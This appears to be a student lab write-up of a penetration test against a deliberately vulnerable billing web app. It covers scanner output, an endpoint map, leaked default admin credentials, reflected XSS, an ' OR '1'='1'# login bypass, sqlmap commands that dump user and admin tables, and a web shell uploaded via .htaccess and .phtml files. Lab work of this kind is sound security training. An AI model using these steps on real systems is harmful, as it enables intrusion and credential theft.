```bash

- Nikto v2.6.1
---------------------------------------------------------------------------
+ Target IP:          192.168.77.80
+ Target Hostname:    192.168.77.80
+ Target Port:        80
+ Platform:           Linux/Unix
+ Start Time:         2026-11-09 20:37:18 (GMT-5)
---------------------------------------------------------------------------
+ Server: Apache/2.4.67 (Debian)
+ [000029] /: Cookie electra_session created without the httponly flag. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies
+ [999997] /robots.txt: Entry '/install-notes.txt' is returned a non-forbidden or redirect HTTP code (200). See: https://portswigger.net/kb/issues/00600600_robots-txt-file
+ [750500] /uploads/: Directory indexing found. See: CWE-548
+ [999997] /robots.txt: Entry '/uploads/' is returned a non-forbidden or redirect HTTP code (200). See: https://portswigger.net/kb/issues/00600600_robots-txt-file
+ [999996] /robots.txt: contains 3 entries which should be manually viewed. See: https://developer.mozilla.org/en-US/docs/Glossary/Robots.txt
+ No CGI Directories found (use '-C all' to force check all possible dirs). CGI tests skipped.
+ [999990] OPTIONS: Allowed HTTP Methods: GET, HEAD .
+ [600050] Apache/2.4.67 appears to be outdated (current is at least 2.4.68).
+ [999979] /images: RFC-1918 IP address found in the 'location' header. The IP is "10.0.2.100". See: https://portswigger.net/kb/issues/00600300_private-ip-addresses-disclosed
+ [999988] /images: The web server may reveal its internal or real IP in the Location header via a request to with HTTP/1.0. The value is "10.0.2.100". See: https://nvd.nist.gov/vuln/detail/CVE-2000-0649
+ [013587] /: Suggested security header missing: content-security-policy. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP
+ [013587] /: Suggested security header missing: permissions-policy. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Permissions-Policy
+ [013587] /: Suggested security header missing: referrer-policy. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Referrer-Policy
+ [013587] /: Suggested security header missing: strict-transport-security. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Strict-Transport-Security
+ [013587] /: Suggested security header missing: x-content-type-options. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Content-Type-Options
+ [000301] /web.config: ASP config file is accessible.
+ [750500] /css/: Directory indexing found. See: CWE-548
+ [001631] /css/: This might be interesting.
+ [750500] /images/: Directory indexing found. See: CWE-548
^[[B^[[B^[[B^[[B^[[B^[[B+ [007342] /: X-Frame-Options header is deprecated and was replaced with the Content-Security-Policy HTTP header with the frame-ancestors directive. See: https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/X-Frame-Options
+ [007352] /: The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type. See: https://www.netsparker.com/web-vulnerability-scanner/vulnerabilities/missing-content-type-header/
+ 8112 requests: 0 errors and 20 items reported on the remote host
+ End Time:           2026-11-09 20:51:28 (GMT-5) (850 seconds)

```

<img width="1663" height="867" alt="image" src="https://github.com/user-attachments/assets/e4e51f6b-9b48-4424-8dfd-94286e878e55" />
Screenshot showing BurpSuite intercepting the http request to lab target at http://192.168.77.80.

Part 2:

<html>
<body>
<!--StartFragment--><b style="font-weight:normal;" id="docs-internal-guid-9ff7f8d2-7fff-eb50-8400-7aee247cd8a0"><div dir="ltr" style="margin-left:-66pt;" align="left">
  |   |   |   |  
-- | -- | -- | -- | --
Endpoint | Method | Who | Where in UI | Interesting input
/login | GET | anyone | login, customer login | Email Address, Password
/regiester | GET | anyone | New connection, Register | Name, Email address, Connection ID, Address, Password, Confirm Password.
/lookup | GET | anyone | Bill lookup | Connection ID
/quick/check | GET | anyone | Quick check | Connection ID
/admin/login | GET | anyone | Staff login, staff | Email Address, Password
/home | GET | customer | My dashboard | n/a
/home/pay | GET | customer | My dashboard > Pay now | n/a
/home/pdf | POST | customer | My dashboard > Download | n/a
/home/profile | GET | customer | My account | Full Name, Email Address, Billing Address, New password.
/home/upload | GET | customer | Upload Documents | Document Upload, Photo Upload.
/admin | GET | admin | Admin dashboard | Add New Bill:Customer ID, Initial reading, Final reading, Month (Fixed options [January-December]), Year (Fixed options [2015-2029]).Update Rate:New rate
/admin/customers | GET | admin | Customers | Name, email, address
/admin/tools,/admin/tools/ping | GET | admin | Diagnostics | IP address
/admin/login, | POST | anyone | Staff | Email Address, Password
/admin/logout | POST | admin | Staff Logout | n/a
/password/reset | GET | anyone | Login > “forgot your password?” | Email Address
/password/email | POST | anyone(need accepted email) | Send Password Reset Link | Using the provided m.halloway account will provide a Swift_transportException error.

</div><br /></b><!--EndFragment-->
</body>
</html>

<img width="1623" height="904" alt="image" src="https://github.com/user-attachments/assets/2221105d-7c49-437f-823b-654eb1f9c07c" />
Screenshot showing `/install-notes.txt` a document with information for logging into the billing operations manager, support suppervisor, and database. 

Both the billing operations manager and support supervisor are able to be logged into using admin login with the credentials found in `/install-notes.txt` 

`billing operations manager : a.deshmukh@electra.lab / admin123 `
`support supervisor : v.malone@electra.lab / trustno1 `

This leaves the database account for later testing. It is possible that similar to the two admin/login accounts with their credentials still the same, the database account will likely remain with the same credentials as well. 

It is also important to note that once signed into an admin account, using the staff login button does not work, and it seems that functionally it is not possible to log out of an account. 

<img width="1169" height="484" alt="image" src="https://github.com/user-attachments/assets/c3ea3163-c8fb-4e6d-a05c-fa7429a67903" />

Screenshot showing `robots.txt` a file that is for telling web scrappers and automated search engines to ignore the `/uploads/`, `/backup/`, and `/install-notes.txt` webpages. 


<img width="1858" height="1114" alt="image" src="https://github.com/user-attachments/assets/783f15f1-81fe-4a05-b31d-bbeabca3a9e1" />

Screenshot showing the Swift_TransportException (530) webpage that appears from `/password/reset` at `/password/email` once an accepted email is entered into the password reset. 

Step 4

<img width="1691" height="961" alt="image" src="https://github.com/user-attachments/assets/b01378c2-6d8a-4150-9b2f-7f85a699f2f5" />

Screenshot showing the alert popup "test" when using reflected XSS in the URL.

<img width="1609" height="1116" alt="image" src="https://github.com/user-attachments/assets/81b81d66-2bdb-4322-b301-cd0fbf9e7538" />
This screenshot shows the unescaped input in the html.

Step 5:
<img width="1773" height="839" alt="image" src="https://github.com/user-attachments/assets/141d0ce5-57d0-4e0b-8286-bed025a2860a" />
Screenshot showing the SQL ' OR '1'='1'# input into the email field with a random password entered

``` bash

' OR '1'='1'#

```

<img width="1867" height="607" alt="image" src="https://github.com/user-attachments/assets/f9602707-eb0f-4af4-86a7-ee659997d3b8" />

Screenshot showing the login to Marcus Holloway after using the command 

<img width="1837" height="644" alt="image" src="https://github.com/user-attachments/assets/1242dca0-a885-4fc4-ac3b-716dae841a94" />
Screenshot showing the login to Anita Deshmukh after using the command. 


Step 6 - 16
<img width="1382" height="852" alt="image" src="https://github.com/user-attachments/assets/023ae999-b874-438b-8646-6b237741ba67" />

Photo showing the .htaccess file being successfully uploaded

<img width="1421" height="833" alt="image" src="https://github.com/user-attachments/assets/bf67bb18-8753-49d3-bc0a-674f1871eac8" />
screenshot showing the note.txt file being successfully uploaded.


<img width="1263" height="441" alt="image" src="https://github.com/user-attachments/assets/1c71ce4c-8eab-4b05-a267-d3e842ced396" />
Screenshot showing the output of the `/note.txt?cmd=id` url being accessed along with the expected results. of `Uid=33(www-data) gid=33(www-data) groups=33(ww-data)`




step 7 - 10 
<img width="1867" height="1130" alt="image" src="https://github.com/user-attachments/assets/71b45c10-4418-4d89-8296-d528a770ef5e" />

Screenshot with SQLmap showing the detection of possible routes for injection.

`sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch --dbms=mysql`


<img width="1887" height="1114" alt="image" src="https://github.com/user-attachments/assets/c30c9805-c039-4246-9de9-565123a19514" />

Screenshot showing the enumeration for which database to target

'sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch --dbs`

<img width="1865" height="1060" alt="image" src="https://github.com/user-attachments/assets/79ea8733-c414-44e9-8a17-63acbad24b33" />

Screenshot with table showing command, showing 'password_resets', 'users', 'admins', and 'bills'

sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch -D electra --tables

<img width="1494" height="1113" alt="image" src="https://github.com/user-attachments/assets/33234c36-cd51-4ef9-b3d9-25d562024a88" />
`sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch -D electra -T users --columns`

<img width="1734" height="1022" alt="image" src="https://github.com/user-attachments/assets/38cd03e9-33cd-4e55-a6c5-eea7a76943a5" />
`sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch \
   -D electra -T users -C name,email,password --dump`

<img width="1921" height="1078" alt="image" src="https://github.com/user-attachments/assets/29de308a-88f7-4d7c-94c3-195a2d8a22f7" />
`sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch \
   -D electra -T admins --dump`

Step 8 -13
<img width="1189" height="439" alt="image" src="https://github.com/user-attachments/assets/1461639b-8c6c-4a14-af42-dbc30a0f8a79" />
Screenshot showing that `.php` files are not allowed for upload. 

<img width="1394" height="654" alt="image" src="https://github.com/user-attachments/assets/aca93e32-a5af-4131-ba61-ef966bc64bcf" />
Screenshot showing the `.phtml` file being allowed to execute. This produces the following results when executed: `Uid=33(www-data) gid=33(www-data) groups=33(ww-data)`



